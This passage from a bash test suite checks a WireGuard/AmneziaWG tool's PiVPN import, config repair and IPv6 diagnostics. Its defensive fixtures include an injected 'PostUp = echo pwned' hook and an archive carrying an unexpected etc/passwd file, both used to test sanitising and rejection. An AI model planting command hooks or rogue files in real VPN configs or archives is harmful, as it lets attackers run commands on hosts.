    ("etc/wireguard/keys/123_priv", "privNum\r\n"),
    ("etc/wireguard/keys/Server_priv", "privSrvC\r\n"),
    (f"etc/wireguard/keys/{long_name_1}_priv", "privLong1\r\n"),
    (f"etc/wireguard/keys/{long_name_2}_priv", "privLong2\r\n"),
    ("etc/wireguard/configs/alice.conf", alice_conf_crlf),
    ("etc/wireguard/configs/.dotclient.conf", dot_conf_with_mtu),
    ("etc/wireguard/configs/user@host.com.conf", alice_conf_crlf),
    ("etc/wireguard/configs/clients.txt", clients_txt_crlf),
    ("home/pi/configs/alice.conf", "DUPLICATE_HOME_SHOULD_BE_SKIPPED"),
    ("root/configs/alice.conf", "DUPLICATE_ROOT_SHOULD_BE_SKIPPED"),
])

# 2. etc/-only PiVPN archive (no home/ or root/) -> must NOT trigger strip_prefix on etc
# Also includes invalid MTU = 99999 and a PostUp hook placed AFTER ### begin bob ### before [Peer]
make_tgz("pivpn-etc-only.tgz", [
    ("etc/wireguard/wg0.conf",
     "[Interface]\n"
     "PrivateKey = k000000000000000000000000000000000000000000=\n"
     "Address = 10.6.0.1/24\n"
     "ListenPort = 51820\n"
     "MTU = 99999\n"
     "\n"
     "### begin bob ###\n"
     "PostUp = echo pwned\n"
     "[Peer]\n"
     "PublicKey = pubBob0000000000000000000000000000000000000=\n"
     "AllowedIPs = 10.6.0.2/32\n"
     "### end bob ###\n"),
    ("etc/wireguard/configs/bob.conf", alice_conf_crlf),
])

# 3. OpenVPN archive -> must abort
make_tgz("pivpn-ovpn.tgz", [
    ("etc/openvpn/server.conf", "port 1194\n"),
    ("home/pi/ovpns/client.ovpn", "client\n"),
])

# 4. Empty stem archives -> must abort
make_tgz("pivpn-empty-conf.tgz", [
    ("etc/wireguard/wg0.conf", "[Interface]\nPrivateKey = k=\nAddress = 10.6.0.1/24\nListenPort = 51820\n"),
    ("etc/wireguard/configs/.conf", "bad"),
])
make_tgz("pivpn-empty-key.tgz", [
    ("etc/wireguard/wg0.conf", "[Interface]\nPrivateKey = k=\nAddress = 10.6.0.1/24\nListenPort = 51820\n"),
    ("etc/wireguard/keys/_priv", "bad"),
])

# 5. Malicious PiVPN archive (unexpected etc/passwd) -> must abort
make_tgz("pivpn-evil.tgz", [
    ("etc/wireguard/wg0.conf", "[Interface]\nPrivateKey = k=\nAddress = 10.6.0.1/24\nListenPort = 51820\n"),
    ("etc/passwd", "root:x:0:0::/root:/bin/bash\n"),
])
PY

run_pivpn_rs() {
  PATH="$WG_BIN:$PATH" PIAWG_DIR="$PIVPN_DIR" REAL_AWG="$WG_BIN/awg" PIAWG_NO_SUDO=1 PIAWG_TEST_DOCKER=1 PIAWG_SKIP_SYNC=1 "$@" "$PIAWG_BIN" -rs "${@:2}"
}

# Reject OpenVPN, empty stems, and malicious archives without touching live files
for bad_arc in pivpn-ovpn.tgz pivpn-empty-conf.tgz pivpn-empty-key.tgz pivpn-evil.tgz; do
  if PATH="$WG_BIN:$PATH" PIAWG_DIR="$PIVPN_DIR" REAL_AWG="$WG_BIN/awg" PIAWG_NO_SUDO=1 PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="bridge" PIAWG_SKIP_SYNC=1 \
     "$PIAWG_BIN" -rs "$bad_arc" -y >/dev/null 2>&1; then
    fail "PiVPN security: '$bad_arc' was unexpectedly accepted"
  fi
done
[[ -f "$PIVPN_DIR/traffic.db" ]] || fail "PiVPN security: rejected archive modified live traffic.db"

# Import etc/-only archive first to verify strip_prefix does NOT strip 'etc',
# PostUp placed after ### begin bob ### before [Peer] is stripped & triggers notice,
# and invalid MTU = 99999 is dropped (no duplicate MTU lines).
etc_out=$(PATH="$WG_BIN:$PATH" PIAWG_DIR="$PIVPN_DIR" REAL_AWG="$WG_BIN/awg" PIAWG_NO_SUDO=1 PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="br0/macvlan" PIAWG_SKIP_SYNC=1 \
  "$PIAWG_BIN" -rs pivpn-etc-only.tgz -y 2>&1) || fail "PiVPN etc/-only import failed: $etc_out"
[[ -f "$PIVPN_DIR/configs/bob.conf" ]] || fail "PiVPN etc/-only import missing bob.conf"
echo "$etc_out" | grep -q "Network Mode (br0/macvlan)" || fail "PiVPN etc/-only missing static br0/macvlan guidance"
! grep -q 'echo pwned' "$PIVPN_DIR/awg0.conf" || fail "PiVPN hook stripper bypass: PostUp after peer marker was not stripped"
echo "$etc_out" | grep -q "hook(s) from wg0.conf were stripped" || fail "PiVPN hook stripper: PostUp after peer marker did not trigger stripped-hooks notice"
[[ "$(grep -ciE '^[[:space:]]*MTU[[:space:]]*=' "$PIVPN_DIR/awg0.conf")" == "1" ]] || fail "PiVPN invalid MTU was not dropped (duplicate MTU lines)"
grep -q '^MTU = 1280$' "$PIVPN_DIR/awg0.conf" || fail "PiVPN invalid MTU was not replaced with default 1280"

# Restore traffic.db & setupVars for full PiVPN import test
echo "dummy-old-db" > "$PIVPN_DIR/traffic.db"
sed -i 's/^PIAWG_SUBNET=.*/PIAWG_SUBNET="10.8.1"/' "$PIVPN_DIR/setupVars.conf"
sed -i 's/^PIAWG_PORT=.*/PIAWG_PORT="443"/' "$PIVPN_DIR/setupVars.conf"

# Full PiVPN import (without -force despite custom PreUp/PostUp hooks!)
full_out=$(PATH="$WG_BIN:$PATH" PIAWG_DIR="$PIVPN_DIR" REAL_AWG="$WG_BIN/awg" PIAWG_NO_SUDO=1 PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="bridge" PIAWG_SKIP_SYNC=1 \
  "$PIAWG_BIN" -rs pivpn-full.tgz -y 2>&1) || fail "PiVPN full import failed: $full_out"

# Verify CRLF stripped, hooks stripped (including post-marker PostUp) + neutral notice, traffic.db removed
! grep -q $'\r' "$PIVPN_DIR/awg0.conf" "$PIVPN_DIR/configs/alice_2.conf" "$PIVPN_DIR/configs/clients.txt" || fail "PiVPN import left CRLF line endings"
! grep -qiE '^(PreUp|SaveConfig)[[:space:]]*=' "$PIVPN_DIR/awg0.conf" || fail "PiVPN import did not strip PreUp/SaveConfig"
! grep -q 'echo custom' "$PIVPN_DIR/awg0.conf" || fail "PiVPN import did not strip custom PostUp hook"
! grep -q 'echo pwned' "$PIVPN_DIR/awg0.conf" || fail "PiVPN import did not strip PostUp placed after peer marker"
grep -q 'MASQUERADE' "$PIVPN_DIR/awg0.conf" || fail "PiVPN import missing clean NAT rule"
grep -q 'iptables -w 5 -t nat -I POSTROUTING -s 10.6.0.0/24 -d 192.168.1.0/24 -j RETURN' "$PIVPN_DIR/awg0.conf" || fail "PiVPN import missing preserved PIAWG_LAN_BYPASS PostUp -j RETURN rule"
grep -q 'iptables -w 5 -t nat -D POSTROUTING -s 10.6.0.0/24 -d 192.168.1.0/24 -j RETURN' "$PIVPN_DIR/awg0.conf" || fail "PiVPN import missing preserved PIAWG_LAN_BYPASS PostDown -j RETURN rule"
grep -q -- '--clamp-mss-to-pmtu' "$PIVPN_DIR/awg0.conf" || fail "PiVPN import missing TCPMSS rule"
echo "$full_out" | grep -q "PIAWG_LAN_BYPASS" || fail "PiVPN import missing neutral PIAWG_LAN_BYPASS notice"
echo "$full_out" | grep -q "do NOT need to rescan QR codes" || fail "PiVPN import missing rename summary notice"
[[ ! -f "$PIVPN_DIR/traffic.db" ]] || fail "PiVPN import did not remove old traffic.db"
[[ -f "$PIVPN_DIR/.obfs_initialized" ]] || fail "PiVPN import did not create .obfs_initialized"
[[ -f "$PIVPN_DIR/keys/server_priv" && -f "$PIVPN_DIR/keys/server_pub" ]] || fail "PiVPN import did not reconstruct server keys"

# Verify 2-pass sanitization & 4-location consistency (ASCII sort locks 'Alice' first, 'alice' -> 'alice_2')
grep -q '^### begin Alice ###' "$PIVPN_DIR/awg0.conf" || fail "PiVPN rename: Alice not locked verbatim"
grep -q '^### begin alice_2 ###' "$PIVPN_DIR/awg0.conf" || fail "PiVPN rename: alice case collision not suffixed _2"
grep -q '^#\[disabled\] ### begin user_host_com ###' "$PIVPN_DIR/awg0.conf" || fail "PiVPN rename: #[disabled] user@host.com not normalized"
grep -q '^### begin c__dotclient ###' "$PIVPN_DIR/awg0.conf" || fail "PiVPN rename: .dotclient not normalized to c__dotclient"
grep -q '^### begin c_123 ###' "$PIVPN_DIR/awg0.conf" || fail "PiVPN rename: 123 not normalized to c_123"
grep -q '^### begin c_Server ###' "$PIVPN_DIR/awg0.conf" || fail "PiVPN rename: Server not normalized to c_Server"
[[ -f "$PIVPN_DIR/keys/user_host_com_priv" && -f "$PIVPN_DIR/configs/user_host_com.conf" ]] || fail "PiVPN rename: keys/configs mismatch for user_host_com"
[[ -f "$PIVPN_DIR/keys/c__dotclient_priv" && -f "$PIVPN_DIR/configs/c__dotclient.conf" ]] || fail "PiVPN rename: keys/configs mismatch for c__dotclient"
grep -q '^c__dotclient ' "$PIVPN_DIR/configs/clients.txt" || fail "PiVPN rename: clients.txt not updated for c__dotclient"

# Verify 123-char collision & 125-char names truncated to <= 120 chars with _2 collision suffix
long1_norm=$(printf 'a%.0s' {1..120})
long2_norm="$(printf 'a%.0s' {1..118})_2"
long125_norm=$(printf 'b%.0s' {1..120})
[[ -f "$PIVPN_DIR/keys/${long1_norm}_priv" && -f "$PIVPN_DIR/keys/${long2_norm}_priv" ]] || fail "PiVPN rename: 123-char collision cap (<=120) failed"
grep -q "^### begin ${long125_norm} ###$" "$PIVPN_DIR/awg0.conf" || fail "PiVPN rename: 125-char name was not truncated to 120 chars"

# Verify clients.txt epoch restore & MTU handling (missing gets 1280, existing 1420 preserved)
[[ "$(stat -c '%Y' "$PIVPN_DIR/configs/alice_2.conf")" == "1700000000" ]] || fail "PiVPN epoch restore failed for alice_2.conf"
[[ "$(stat -c '%Y' "$PIVPN_DIR/configs/c__dotclient.conf")" == "1700000100" ]] || fail "PiVPN epoch restore failed for c__dotclient.conf"
grep -q '^MTU = 1280$' "$PIVPN_DIR/configs/alice_2.conf" || fail "PiVPN missing MTU was not injected as 1280"
grep -q '^MTU = 1420$' "$PIVPN_DIR/configs/c__dotclient.conf" || fail "PiVPN existing MTU = 1420 was overwritten"

# Verify setupVars.conf: PIAWG_LAN_BYPASS preserved, PIAWG_SUBNET/PORT/MTU updated, env_diffs with IPv6 [host]:port & bridge guidance
grep -q '^PIAWG_LAN_BYPASS="192.168.1.0/24"$' "$PIVPN_DIR/setupVars.conf" || fail "PiVPN import overwrote PIAWG_LAN_BYPASS"
grep -q '^PIAWG_SUBNET="10.6.0"$' "$PIVPN_DIR/setupVars.conf" || fail "PiVPN import did not update PIAWG_SUBNET to 10.6.0"
grep -q '^PIAWG_PORT="51820"$' "$PIVPN_DIR/setupVars.conf" || fail "PiVPN import did not update PIAWG_PORT to 51820"
echo "$full_out" | grep -q "PIAWG_SUBNET        : 10.8.1 -> 10.6.0" || fail "PiVPN env_diffs missing PIAWG_SUBNET"
echo "$full_out" | grep -q "PIAWG_PORT          : 443 -> 51820" || fail "PiVPN env_diffs missing PIAWG_PORT"
echo "$full_out" | grep -q "Inferred from imported PiVPN client configs (not written to setupVars.conf" || fail "PiVPN import missing separate inferred hints header"
echo "$full_out" | grep -q "PIAWG_HOST          : 2001:db8::42 (current: old.example.com)" || fail "PiVPN inferred hints missing IPv6 [host]:port PIAWG_HOST"
echo "$full_out" | grep -q "PIAWG_DNS1          : 1.1.1.1 (current: 9.9.9.9)" || fail "PiVPN inferred hints missing PIAWG_DNS1"
echo "$full_out" | grep -q "PIAWG_DNS2          : 8.8.8.8 (current: (empty))" || fail "PiVPN inferred hints missing PIAWG_DNS2"
echo "$full_out" | grep -q "Network Mode (bridge)" || fail "PiVPN import missing static bridge guidance"

# Converter -> entrypoint.sh idempotency: run entrypoint.sh twice against converter-produced awg0.conf
# and assert PostUp, PostDown, and -j RETURN rule counts remain identical across both runs
pivpn_ep_run1=$(PATH="$WG_BIN:$PATH" PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$PIVPN_DIR" REAL_AWG="$WG_BIN/awg" AWG_QUICK="$WG_BIN/awg-quick" \
  PIAWG_HOST="old.example.com" PIAWG_SUBNET="10.8.1" PIAWG_PORT="51820" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="0" PIAWG_LAN_BYPASS="192.168.1.0/24" \
  "$ENTRYPOINT_BIN" 2>&1) || fail "PiVPN converter -> entrypoint.sh run 1 failed: $pivpn_ep_run1"
pivpn_pu_1=$(grep -cE '^PostUp[[:space:]]*=' "$PIVPN_DIR/awg0.conf")
pivpn_pd_1=$(grep -cE '^PostDown[[:space:]]*=' "$PIVPN_DIR/awg0.conf")
pivpn_ret_1=$(grep -c -- '-j RETURN' "$PIVPN_DIR/awg0.conf")
(( pivpn_pu_1 == 2 && pivpn_pd_1 == 2 && pivpn_ret_1 == 2 )) || \
  fail "PiVPN converter -> entrypoint.sh run 1 unexpected rule counts (PostUp=$pivpn_pu_1, PostDown=$pivpn_pd_1, RETURN=$pivpn_ret_1)"

pivpn_ep_run2=$(PATH="$WG_BIN:$PATH" PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$PIVPN_DIR" REAL_AWG="$WG_BIN/awg" AWG_QUICK="$WG_BIN/awg-quick" \
  PIAWG_HOST="old.example.com" PIAWG_SUBNET="10.8.1" PIAWG_PORT="51820" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="0" PIAWG_LAN_BYPASS="192.168.1.0/24" \
  "$ENTRYPOINT_BIN" 2>&1) || fail "PiVPN converter -> entrypoint.sh run 2 failed: $pivpn_ep_run2"
pivpn_pu_2=$(grep -cE '^PostUp[[:space:]]*=' "$PIVPN_DIR/awg0.conf")
pivpn_pd_2=$(grep -cE '^PostDown[[:space:]]*=' "$PIVPN_DIR/awg0.conf")
pivpn_ret_2=$(grep -c -- '-j RETURN' "$PIVPN_DIR/awg0.conf")
(( pivpn_pu_2 == pivpn_pu_1 && pivpn_pd_2 == pivpn_pd_1 && pivpn_ret_2 == pivpn_ret_1 )) || \
  fail "PiVPN converter -> entrypoint.sh idempotency failed (PostUp $pivpn_pu_1->$pivpn_pu_2, PostDown $pivpn_pd_1->$pivpn_pd_2, RETURN $pivpn_ret_1->$pivpn_ret_2)"

pass "[Import/PiVPN] Sanitize WireGuard imports in 2 passes with epochs, hook stripping, env_diffs, and security guards"

# ------------------------------------------------------------------------------
# 37. v1.8.0: entrypoint.sh subnet precedence, INFO/WARNING split, NAT/TCPMSS repair & peer-marker guards
# ------------------------------------------------------------------------------
EP18_DIR="$TMP_ROOT/ep18_test"
mkdir -p "$EP18_DIR/keys" "$EP18_DIR/configs" "$EP18_DIR/backups"
echo "ep18PRIV00000000000000000000000000000000000=" > "$EP18_DIR/keys/server_priv"
echo "ep18PUB000000000000000000000000000000000000=" > "$EP18_DIR/keys/server_pub"
# Craft awg0.conf with 10.6.0.1/24, missing MTU, missing NAT PostUp (with orphan NAT PostDown),
# missing TCPMSS PostUp (with orphan TCPMSS PostDown), and peer markers immediately after [Interface]
cat << 'EOF' > "$EP18_DIR/awg0.conf"
[Interface]
Address = 10.6.0.1/24
ListenPort = 51820
PrivateKey = ep18PRIV00000000000000000000000000000000000=
PostDown = iptables -D FORWARD -i %i -j ACCEPT; iptables -t nat -D POSTROUTING -o old0 -j MASQUERADE
PostDown = iptables -D FORWARD -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu
#[disabled] ### begin disabledpeer ###
#[disabled] [Peer]
#[disabled] PublicKey = pubDis0000000000000000000000000000000000000=
#[disabled] AllowedIPs = 10.6.0.2/32
#[disabled] ### end disabledpeer ###
### begin activepeer ###
[Peer]
PublicKey = pubAct0000000000000000000000000000000000000=
AllowedIPs = 10.6.0.3/32
### end activepeer ###
EOF
chmod 600 "$EP18_DIR/awg0.conf" "$EP18_DIR/keys/"*

# Case A: Fresh setupVars.conf creation when awg0.conf exists -> cur_sub (10.6.0) synced, default PIAWG_SUBNET=10.8.1 logs INFO (not WARNING),
# missing NAT & orphan TCPMSS PostDown repaired BEFORE #[disabled] ### begin disabledpeer ###
ep_info_out=$(PATH="$WG_BIN:$PATH" PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP18_DIR" REAL_AWG="$WG_BIN/awg" AWG_QUICK="$WG_BIN/awg-quick" \
  PIAWG_HOST="ep18.example.com" PIAWG_SUBNET="10.8.1" PIAWG_MTU="1300" PIAWG_IPV6_BLOCK="0" \
  "$ENTRYPOINT_BIN" 2>&1) || fail "ep18 Case A failed: $ep_info_out"

grep -q '^PIAWG_SUBNET="10.6.0"$' "$EP18_DIR/setupVars.conf" || fail "ep18: fresh setupVars.conf did not receive cur_sub=10.6.0"
echo "$ep_info_out" | grep -q "INFO: PIAWG_SUBNET (10.8.1.0/24, default) differs from existing" || fail "ep18: expected INFO log for default subnet mismatch: $ep_info_out"
! echo "$ep_info_out" | grep -q "WARNING: PIAWG_SUBNET" || fail "ep18: default 10.8.1 mismatch should log INFO, not WARNING"

# Verify orphan PostDown lines were stripped (exactly 1 NAT PostUp/PostDown and 1 TCPMSS PostUp/PostDown)
[[ "$(grep -c 'MASQUERADE' "$EP18_DIR/awg0.conf")" == "2" ]] || fail "ep18: orphan NAT PostDown not stripped cleanly"
[[ "$(grep -c -- '--clamp-mss-to-pmtu' "$EP18_DIR/awg0.conf")" == "2" ]] || fail "ep18: orphan TCPMSS PostDown not stripped cleanly"

# Verify escaped peer-marker insertion guard: MTU, NAT PostUp/PostDown, and TCPMSS PostUp/PostDown all appear BEFORE `#[disabled] ### begin disabledpeer ###`
python3 - "$EP18_DIR/awg0.conf" << 'PY' || fail "ep18: peer-marker insertion guard failed"
import sys
lines = open(sys.argv[1]).read().splitlines()
marker_idx = next(i for i, l in enumerate(lines) if l.startswith("#[disabled] ### begin disabledpeer ###"))
mtu_idx = next(i for i, l in enumerate(lines) if l.startswith("MTU = 1300"))
nat_idx = next(i for i, l in enumerate(lines) if "MASQUERADE" in l and l.startswith("PostUp"))
mss_idx = next(i for i, l in enumerate(lines) if "--clamp-mss-to-pmtu" in l and l.startswith("PostUp"))
assert mtu_idx < marker_idx, f"MTU inserted after peer marker ({mtu_idx} >= {marker_idx})"
assert nat_idx < marker_idx, f"NAT PostUp inserted after peer marker ({nat_idx} >= {marker_idx})"
assert mss_idx < marker_idx, f"TCPMSS PostUp inserted after peer marker ({mss_idx} >= {marker_idx})"
PY

# Case B: Non-default PIAWG_SUBNET=10.9.9 logs WARNING, existing setupVars.conf retains cur_sub=10.6.0,
# and missing NAT repair respects PIAWG_LAN_BYPASS from setupVars.conf when env is unset!
sed -i 's/^PIAWG_LAN_BYPASS=.*/PIAWG_LAN_BYPASS="192.168.50.0\/24"/' "$EP18_DIR/setupVars.conf"
sed -i '/MASQUERADE/d' "$EP18_DIR/awg0.conf"
ep_warn_out=$(PATH="$WG_BIN:$PATH" PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP18_DIR" REAL_AWG="$WG_BIN/awg" AWG_QUICK="$WG_BIN/awg-quick" \
  PIAWG_HOST="ep18.example.com" PIAWG_SUBNET="10.9.9" PIAWG_IPV6_BLOCK="0" \
  "$ENTRYPOINT_BIN" 2>&1) || fail "ep18 Case B failed: $ep_warn_out"
echo "$ep_warn_out" | grep -q "WARNING: PIAWG_SUBNET (10.9.9.0/24) differs from existing" || fail "ep18: expected WARNING for non-default subnet mismatch: $ep_warn_out"
grep -q '^PIAWG_SUBNET="10.6.0"$' "$EP18_DIR/setupVars.conf" || fail "ep18: existing setupVars.conf did not preserve cur_sub=10.6.0"
grep -q '192.168.50.0/24 -j RETURN' "$EP18_DIR/awg0.conf" || fail "ep18: missing NAT repair did not fall back to setupVars.conf PIAWG_LAN_BYPASS"

# Case C: Idempotency — re-run entrypoint.sh a second time on the repaired config and verify identical PostUp/PostDown counts
ep18_postup_before=$(grep -cE '^PostUp[[:space:]]*=' "$EP18_DIR/awg0.conf")
ep18_postdown_before=$(grep -cE '^PostDown[[:space:]]*=' "$EP18_DIR/awg0.conf")
ep_idem_out=$(PATH="$WG_BIN:$PATH" PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP18_DIR" REAL_AWG="$WG_BIN/awg" AWG_QUICK="$WG_BIN/awg-quick" \
  PIAWG_HOST="ep18.example.com" PIAWG_SUBNET="10.9.9" PIAWG_IPV6_BLOCK="0" \
  "$ENTRYPOINT_BIN" 2>&1) || fail "ep18 Case C (idempotency) failed: $ep_idem_out"
ep18_postup_after=$(grep -cE '^PostUp[[:space:]]*=' "$EP18_DIR/awg0.conf")
ep18_postdown_after=$(grep -cE '^PostDown[[:space:]]*=' "$EP18_DIR/awg0.conf")
(( ep18_postup_after == ep18_postup_before && ep18_postdown_after == ep18_postdown_before )) || \
  fail "ep18 idempotency failed: PostUp $ep18_postup_before->$ep18_postup_after, PostDown $ep18_postdown_before->$ep18_postdown_after"
[[ "$(grep -c 'MASQUERADE' "$EP18_DIR/awg0.conf")" == "2" ]] || fail "ep18 idempotency: MASQUERADE count drifted"
[[ "$(grep -c -- '--clamp-mss-to-pmtu' "$EP18_DIR/awg0.conf")" == "2" ]] || fail "ep18 idempotency: TCPMSS count drifted"
pass "[Entrypoint] Enforce subnet precedence, INFO/WARNING split, NAT/TCPMSS repair, and peer-marker guards"

# ------------------------------------------------------------------------------
# 38. v1.8.0: piawg -d inactive IPv6 leak prevention warning & dual-mode forwarding hint
# ------------------------------------------------------------------------------
DBG_V6_DIR="$TMP_ROOT/dbg_v6_warn"
mkdir -p "$DBG_V6_DIR/keys" "$DBG_V6_DIR/configs"
cat << 'EOF' > "$DBG_V6_DIR/awg0.conf"
[Interface]
Address = 10.8.1.1/24
ListenPort = 443
PrivateKey = dbgv6PRIV0000000000000000000000000000000000=
EOF
chmod 600 "$DBG_V6_DIR/awg0.conf"
chmod 700 "$DBG_V6_DIR/keys" "$DBG_V6_DIR/configs"

# Case 1: PIAWG_IPV6_BLOCK=1 in setupVars.conf with no IPv6 ULA in awg0.conf -> emits [WARN]
cat << 'EOF' > "$DBG_V6_DIR/setupVars.conf"
PIAWG_HOST="vpn.example.com"
PIAWG_PORT="443"
PIAWG_IPV6_BLOCK="1"
EOF
dbg_v6_on=$(PIAWG_DIR="$DBG_V6_DIR" "$PIAWG_BIN" -d 2>&1 || true)
echo "$dbg_v6_on" | grep -q "WARN.*IPv6 leak prevention is enabled (PIAWG_IPV6_BLOCK=1) but inactive" || \
  fail "piawg -d did not warn when PIAWG_IPV6_BLOCK=1 and no IPv6 ULA (got: $dbg_v6_on)"

# Case 2: PIAWG_IPV6_BLOCK unset in setupVars.conf and env -> defaults to 1 and emits [WARN]
cat << 'EOF' > "$DBG_V6_DIR/setupVars.conf"
PIAWG_HOST="vpn.example.com"
PIAWG_PORT="443"
EOF
dbg_v6_unset=$(env -u PIAWG_IPV6_BLOCK PIAWG_DIR="$DBG_V6_DIR" "$PIAWG_BIN" -d 2>&1 || true)
echo "$dbg_v6_unset" | grep -q "WARN.*IPv6 leak prevention is enabled (PIAWG_IPV6_BLOCK=1) but inactive" || \
  fail "piawg -d did not warn when PIAWG_IPV6_BLOCK is unset and no IPv6 ULA (got: $dbg_v6_unset)"

# Case 3: PIAWG_IPV6_BLOCK=0 in setupVars.conf with no IPv6 ULA -> no IPv6 inactive warning
cat << 'EOF' > "$DBG_V6_DIR/setupVars.conf"
PIAWG_HOST="vpn.example.com"
PIAWG_PORT="443"
PIAWG_IPV6_BLOCK="0"
EOF
dbg_v6_off=$(env -u PIAWG_IPV6_BLOCK PIAWG_DIR="$DBG_V6_DIR" "$PIAWG_BIN" -d 2>&1 || true)
! echo "$dbg_v6_off" | grep -q "IPv6 leak prevention is enabled" || \
  fail "piawg -d emitted IPv6 warning despite PIAWG_IPV6_BLOCK=0 (got: $dbg_v6_off)"

# Case 4: entrypoint.sh forwarding=0 hint mentions both bridge/ipvlan (--sysctl) and network_mode: host (host OS /etc/sysctl.d/)
DBG_V6_PROC="$TMP_ROOT/dbg_v6_proc"
mkdir -p "$DBG_V6_PROC"
echo "0" > "$DBG_V6_PROC/disable_ipv6"
echo "0" > "$DBG_V6_PROC/forwarding"
dbg_fwd_hint=$(
  PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$DBG_V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$TMP_ROOT/dbg_v6_hint" PIAWG_HOST="vpn.example.com" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$dbg_fwd_hint" | grep -q -- "--sysctl net.ipv6.conf.all.forwarding=1" || fail "forwarding hint missing --sysctl guidance (got: $dbg_fwd_hint)"
echo "$dbg_fwd_hint" | grep -q "network_mode: host" || fail "forwarding hint missing network_mode: host guidance (got: $dbg_fwd_hint)"
echo "$dbg_fwd_hint" | grep -q "/etc/sysctl.d/" || fail "forwarding hint missing host OS /etc/sysctl.d/ guidance (got: $dbg_fwd_hint)"
pass "[Diagnostics] Warn on inactive IPv6 leak prevention and show dual-mode forwarding hint"

# ------------------------------------------------------------------------------
# 39. piawg -sync -ipv6 backfill, split-tunnel protection, disabled peers & -d [INFO] hint
# ------------------------------------------------------------------------------
SYNC_V6_DIR="$TMP_ROOT/sync_v6_test"
SYNC_V6_EXPORT="$TMP_ROOT/sync_v6_export"
mkdir -p "$SYNC_V6_DIR/keys" "$SYNC_V6_DIR/configs" "$SYNC_V6_EXPORT"
echo "syncv6PRIV000000000000000000000000000000000=" > "$SYNC_V6_DIR/keys/server_priv"
echo "syncv6PUB0000000000000000000000000000000000=" > "$SYNC_V6_DIR/keys/server_pub"
cat << 'EOF' > "$SYNC_V6_DIR/setupVars.conf"
PIAWG_HOST="v6sync.example.com"
PIAWG_PORT="51820"
PIAWG_SUBNET="10.8.9"
PIAWG_MTU="1280"
PIAWG_DNS1="1.1.1.1"
PIAWG_USE_PSK="1"
PIAWG_IPV6_BLOCK="1"
EOF
printf 'PIAWG_EXPORT_DIR="%s"\n' "$SYNC_V6_EXPORT" >> "$SYNC_V6_DIR/setupVars.conf"

# Start with IPv4-only server (no ULA) to test prerequisite failure
cat << 'EOF' > "$SYNC_V6_DIR/awg0.conf"
[Interface]
Address = 10.8.9.1/24
ListenPort = 51820
MTU = 1280
PrivateKey = syncv6PRIV000000000000000000000000000000000=
Jc = 4
Jmin = 40
Jmax = 70
S1 = 15
S2 = 25
H1 = 100000-200000
H2 = 300000-400000
H3 = 500000-600000
H4 = 700000-800000
EOF
chmod 600 "$SYNC_V6_DIR/awg0.conf" "$SYNC_V6_DIR/keys/"*
chmod 700 "$SYNC_V6_DIR/keys" "$SYNC_V6_DIR/configs"

# Case 1: Server IPv6 ULA inactive -> piawg -sync -ipv6 exits non-zero cleanly
if no_ula_out=$(PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -sync -ipv6 2>&1); then
  fail "sync -ipv6 should fail when server IPv6 ULA is inactive"
fi
echo "$no_ula_out" | grep -q "PIAWG_IPV6_BLOCK=1" || fail "sync -ipv6 missing inactive ULA guidance: $no_ula_out"

# Enable server IPv6 ULA in awg0.conf
sed -i 's|^Address = 10.8.9.1/24$|Address = 10.8.9.1/24, fd42:1234:5678::1/64|' "$SYNC_V6_DIR/awg0.conf"

# Create IPv4-only clients:
# - phone (active full-tunnel, custom Endpoint/MTU to verify untouched)
# - all (client literally named 'all', active full-tunnel)
# - tablet (disabled via piawg -off, full-tunnel)
# - splitclient (active split-tunnel: AllowedIPs = 10.8.9.0/24, 192.168.1.0/24)
# - dualclient (already dual-stack)
PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -a phone -ipv4 -y >/dev/null
PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -a all -ipv4 -y >/dev/null
PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -a tablet -ipv4 -y >/dev/null
PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -a splitclient -ipv4 -y >/dev/null
PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -a dualclient -y >/dev/null

# Customize phone's Endpoint and MTU to prove -sync -ipv6 does NOT touch them
sed -i 's|^Endpoint = .*|Endpoint = custom-ep.example.net:9999|' "$SYNC_V6_DIR/configs/phone.conf"
sed -i 's|^MTU = .*|MTU = 1380|' "$SYNC_V6_DIR/configs/phone.conf"
phone_priv_before=$(awk -F' = ' '/^PrivateKey = /{print $2}' "$SYNC_V6_DIR/configs/phone.conf")
phone_psk_before=$(awk -F' = ' '/^PresharedKey = /{print $2}' "$SYNC_V6_DIR/configs/phone.conf")
phone_jc_before=$(awk -F' = ' '/^Jc = /{print $2}' "$SYNC_V6_DIR/configs/phone.conf")

# Convert splitclient to split-tunnel
sed -i 's|^AllowedIPs = .*|AllowedIPs = 10.8.9.0/24, 192.168.1.0/24|' "$SYNC_V6_DIR/configs/splitclient.conf"

# Disable tablet
PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -off tablet -y >/dev/null

# Verify argument validation: cannot mix -all with <client>, unknown flags rejected
if PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -sync -ipv6 -all phone >/dev/null 2>&1; then
  fail "sync -ipv6 should reject combining -all with <client>"
fi
if PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -sync -ipv6 -bogus >/dev/null 2>&1; then
  fail "sync -ipv6 should reject unknown option"
fi

# Case 2: piawg -d prints [INFO] 3 full-tunnel client(s) are IPv4-only (phone, all, tablet; excludes splitclient & dualclient)
